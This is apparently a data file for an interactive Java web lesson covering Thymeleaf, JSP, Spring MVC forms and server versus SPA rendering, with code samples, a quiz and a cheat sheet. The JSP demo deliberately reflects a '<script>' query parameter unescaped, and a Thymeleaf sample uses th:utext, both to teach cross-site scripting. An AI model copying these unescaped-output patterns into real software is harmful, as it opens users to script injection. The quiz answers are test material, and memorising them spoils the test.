        'Fragments also make it possible to refresh a **part** of a page: the controller returns `"items :: table"`, and the server renders only the table. With a small library such as **htmx** the browser exchanges just this piece. You get a modern feel without a JavaScript framework and without a JSON API: an approach that is spreading quickly for internal tools.'],
      c: ['tip', 'return "items :: table"; renders only the fragment.'], on: ['view'], o: { mem: { c: ['layout.html', ':: menu', ':: footer', 'items.html'], hl: [1, 2] } }, note: '<button hx-get="/items?page=2" hx-target="#table">More</button>', m: ['100 pages', '1 fragment', 'same menu'] },
    { tag: 'TRADE-OFF', n: 'Server or SPA', h: 'When is which the right choice?',
      p: ['**Server rendering**: content visible immediately, good for search engines, a single deployment, login by session cookie. Each click loads a page (or a fragment). **Single-page application** (React, Angular): fluid, rich interaction, works against the same API as the mobile app; for that two projects, tokens or CORS, more JavaScript and a slower first view.',
        'Many teams choose an SPA out of habit for a form with five fields. Ask instead: how interactive is it? Is there a second client for the API? Who maintains the frontend? For admin pages, forms and e-mails Thymeleaf is quicker to build. In React Server Components and similar approaches rendering on the server is coming back in the JavaScript world too.'],
      c: ['key', 'Interactivity and number of clients decide, not fashion.'], on: ['browser', 'view'], o: { mem: { c: ['admin tool → Thymeleaf', 'mail → Thymeleaf', 'editor, map, chat → SPA'], hl: [0, 1] } }, note: 'HTML from the server   |   JSON + JavaScript', m: ['5 forms', 'Thymeleaf', 'one project'],
      table: [['', 'JSP', 'Thymeleaf', 'SPA + REST'], ['Executable JAR', 'no', 'yes', 'yes'], ['Escapes by default', 'no', 'yes (th:text)', 'yes (React, Angular)'], ['Preview without a server', 'no', 'yes', 'partly'], ['New projects', 'no', 'internal tools, mail', 'interactive UIs']] },
    { tag: 'CASE', n: 'Operations', h: 'Small causes, long searches',
      p: ['In development you change a template and see nothing: the cache. `spring.thymeleaf.cache=false` in the dev profile (DevTools does it for you). “Error resolving template [item]”: the file is not in `templates/`, or upper and lower case differ; that works on Windows and fails on Linux. A return value `"/item"` with a leading slash works in the IDE and not in the JAR.',
        'Another classic: the template calls `order.customer.name`, the customer is loaded lazily, and the transaction has ended long ago: `LazyInitializationException` in the middle of the page. Spring Boot hides it with “open session in view”, which is switched on by default and keeps a database connection during rendering. It is better to load in the service what the view needs, as a DTO.'],
      c: ['warn', 'A template that triggers SQL is the scriptlet in a new disguise.'], bad: ['view'], on: ['model'], o: { mem: { c: ['template cache', 'templates/Item.html ≠ item.html', 'lazy in the view'], hl: [2] } }, note: 'spring.jpa.open-in-view=false', m: ['page', 'lazy loading', 'exception'] },
    { tag: 'RECAP', n: 'The rules', h: 'What to remember',
      p: ['The controller fills a model and names a view, the engine makes HTML out of it. JSP becomes a servlet and belongs to the past; Thymeleaf is HTML with attributes and belongs to the present of many internal tools.',
        'Three rules carry over to any template language: escape each output, bind forms to a class of their own, and redirect after success. If you can justify these three, you have passed the part of the interview on server-side web pages.'],
      c: ['key', 'Escape, own form class, Post/Redirect/Get.'], on: ['browser', 'ctrl', 'model', 'view'], o: { mem: { c: ['escape', 'form class', 'redirect'], hl: [0, 1, 2] } }, note: 'th:text · record ItemForm · redirect:/items/7', m: ['data', 'template', 'safe HTML'],
      table: [['Want', 'Thymeleaf', 'JSP'], ['text', 'th:text="${x}"', '<c:out value="${x}"/>'], ['loop', 'th:each="i : ${items}"', '<c:forEach>'], ['condition', 'th:if', '<c:if>'], ['link', 'th:href="@{/a(id=1)}"', '<c:url>'], ['include', 'th:replace="~{f :: x}"', '<jsp:include>']] },
  ],
  code: { title: 'JAVA', name: 'Main.java', lib: 'Thymeleaf 3.1 and Spring Expression', src: `import org.springframework.expression.spel.standard.SpelExpressionParser;
import org.springframework.expression.spel.support.*;
import org.thymeleaf.TemplateEngine;
import org.thymeleaf.context.*;
import org.thymeleaf.standard.StandardDialect;
import org.thymeleaf.standard.expression.*;
import org.thymeleaf.templateresolver.StringTemplateResolver;
import java.util.*;

public class Main {
  public record Item(String name, int price) {}

  /** \${...} through SpEL, as the Spring integration of Thymeleaf does it. */
  static class Spel implements IStandardVariableExpressionEvaluator {
    private final SpelExpressionParser parser = new SpelExpressionParser();
    @Override public Object evaluate(IExpressionContext c, IStandardVariableExpression e, StandardExpressionExecutionContext x) {
      Map<String, Object> model = new HashMap<>();
      for (String name : c.getVariableNames()) model.put(name, c.getVariable(name));
      var context = new StandardEvaluationContext(model);
      context.addPropertyAccessor(new MapAccessor());
      return parser.parseExpression(e.getExpression()).getValue(context);
    }
  }

  public static void main(String[] args) {
    var dialect = new StandardDialect();
    dialect.setVariableExpressionEvaluator(new Spel());
    var engine = new TemplateEngine();
    engine.setDialect(dialect);
    engine.setTemplateResolver(new StringTemplateResolver());       // the template is the string itself

    var model = new Context(Locale.ENGLISH, Map.of(
        "title", "<b>Pens</b> & ink",
        "items", List.of(new Item("Pen", 3), new Item("Ink", 12)),
        "admin", false));
    System.out.print(engine.process("""
        <h1 th:text="\${title}">Sample title</h1>
        <p th:utext="\${title}">unescaped: dangerous</p>
        <ul>
          <li th:each="i, st : \${items}" th:classappend="\${i.price > 10} ? 'big'" th:text="|\${st.count}. \${i.name}|">x</li>
        </ul>
        <a th:href="@{https://shop.test/item(id=5,q='a b')}">link</a>
        <button th:if="\${admin}">Delete everything</button>
        """, model));
  }
}`, out: `<h1>&lt;b&gt;Pens&lt;/b&gt; &amp; ink</h1>
<p><b>Pens</b> & ink</p>
<ul>
  <li>1. Pen</li>
  <li class="big">2. Ink</li>
</ul>
<a href="https://shop.test/item?id=5&amp;q=a%20b">link</a>` },
  codes: [
    { title: 'JAVA', name: 'JspDemo.java', lib: 'Tomcat 11 (tomcat-embed-jasper, tomcat-embed-el, ecj)', note: 'A JSP in an embedded Tomcat: look at the unescaped output and at the files which Jasper has generated.', src: `import jakarta.servlet.ServletException;
import jakarta.servlet.http.*;
import org.apache.catalina.startup.Tomcat;
import java.io.IOException;
import java.net.URI;
import java.net.http.*;
import java.nio.file.*;

public class JspDemo {
  public static class Item {
    public String getName() { return "<Pen>"; }
  }
  static class Show extends HttpServlet {                                   // the controller
    @Override protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws ServletException, IOException {
      req.setAttribute("item", new Item());                                 // the model
      req.getRequestDispatcher("/WEB-INF/item.jsp").forward(req, resp);     // the view
    }
  }

  public static void main(String[] args) throws Exception {
    Path base = Files.createTempDirectory("tomcat"), web = base.resolve("web");
    Files.createDirectories(web.resolve("WEB-INF"));
    Files.writeString(web.resolve("WEB-INF/item.jsp"), """
        <%@ page contentType="text/html;charset=UTF-8" %><h1>\${item.name}</h1>
        <% for (int i = 1; i <= 2; i++) { %><i><%= i %></i><% } %>
        <p>\${param.q}</p>""");
    Tomcat tomcat = new Tomcat();
    tomcat.setBaseDir(base.toString());
    tomcat.setPort(0);
    tomcat.getConnector();
    var ctx = tomcat.addContext("", web.toString());
    ctx.addServletContainerInitializer(new org.apache.jasper.servlet.JasperInitializer(), null);
    var jsp = ctx.createWrapper();
    jsp.setName("jsp");
    jsp.setServletClass("org.apache.jasper.servlet.JspServlet");
    ctx.addChild(jsp);
    ctx.addServletMappingDecoded("*.jsp", "jsp");
    Tomcat.addServlet(ctx, "show", new Show());
    ctx.addServletMappingDecoded("/item", "show");
    tomcat.start();
    for (String path : new String[]{"/item?q=%3Cscript%3E", "/WEB-INF/item.jsp"}) {
      var uri = URI.create("http://localhost:" + tomcat.getConnector().getLocalPort() + path);
      var r = HttpClient.newHttpClient().send(HttpRequest.newBuilder(uri).build(), HttpResponse.BodyHandlers.ofString());
      System.out.println(path + " -> " + r.statusCode());
      if (r.statusCode() == 200) System.out.println(r.body());
    }
    tomcat.stop();
    tomcat.destroy();
    try (var files = Files.walk(base.resolve("work"))) {
      files.map(f -> f.getFileName().toString()).filter(f -> f.startsWith("item_jsp")).sorted().forEach(System.out::println);
    }
  }
}`, out: `/item?q=%3Cscript%3E -> 200
<h1><Pen></h1>
<i>1</i><i>2</i>
<p><script></p>
/WEB-INF/item.jsp -> 404
item_jsp.class
item_jsp.java` },
    { title: 'JAVA', name: 'ItemController.java', norun: true, note: 'Form, errors, redirect: the usual shape in Spring MVC.', src: `@Controller
@RequestMapping("/items")
class ItemController {
  private final ItemService items;
  ItemController(ItemService items) { this.items = items; }

  record ItemForm(@NotBlank String name, @Min(1) int price) {}

  @GetMapping("/new")
  String form(Model model) {
    model.addAttribute("form", new ItemForm("", 1));
    return "item-form";                                        // templates/item-form.html
  }

  @PostMapping
  String create(@Valid @ModelAttribute("form") ItemForm form, BindingResult errors, RedirectAttributes redirect) {
    if (errors.hasErrors()) return "item-form";                // same page, entries and messages are kept
    long id = items.create(form.name(), form.price());
    redirect.addFlashAttribute("msg", "Saved");
    return "redirect:/items/" + id;                            // Post/Redirect/Get
  }

  @GetMapping("/{id}")
  String show(@PathVariable long id, Model model) {
    model.addAttribute("item", items.get(id));
    return "item";
  }
}` },
    { title: 'HTML', name: 'templates/item-form.html', src: `<form th:object="\${form}" th:action="@{/items}" method="post">
  <label>Name <input th:field="*{name}"></label>
  <span class="error" th:if="\${#fields.hasErrors('name')}" th:errors="*{name}">message</span>
  <label>Price <input type="number" th:field="*{price}"></label>
  <span class="error" th:errors="*{price}">message</span>
  <button>Save</button>
</form>` },
  ],
  quiz: [
    ['What becomes of a JSP at the first request?', ['A servlet class', 'A JSON document', 'A JavaScript file', 'A Thymeleaf template'], 0, 'Jasper generates and compiles a servlet.'],
    ['Which output in Thymeleaf is open to XSS?', ['th:text', 'th:value', 'th:utext', 'th:href'], 2, 'The u stands for unescaped.'],
    ['What do you return after a form has been saved successfully?', ['The same view', 'A redirect', 'null', '204'], 1, 'Then reloading does not post again.'],
  ],
  cheat: ['Controller: fill the model, return the name of the view.', '@RestController returns the string itself, @Controller looks for a template.', 'JSP → servlet → class; not in an executable Boot JAR.', 'Thymeleaf: ${model} *{object} @{link} #{message}.', 'th:text escapes; th:utext and JSP ${…} do not.', 'BindingResult directly after the @Valid parameter.', 'Error: same view. Success: redirect + flash attribute.', 'Form class of its own, never the entity (mass assignment).'],
}),
};
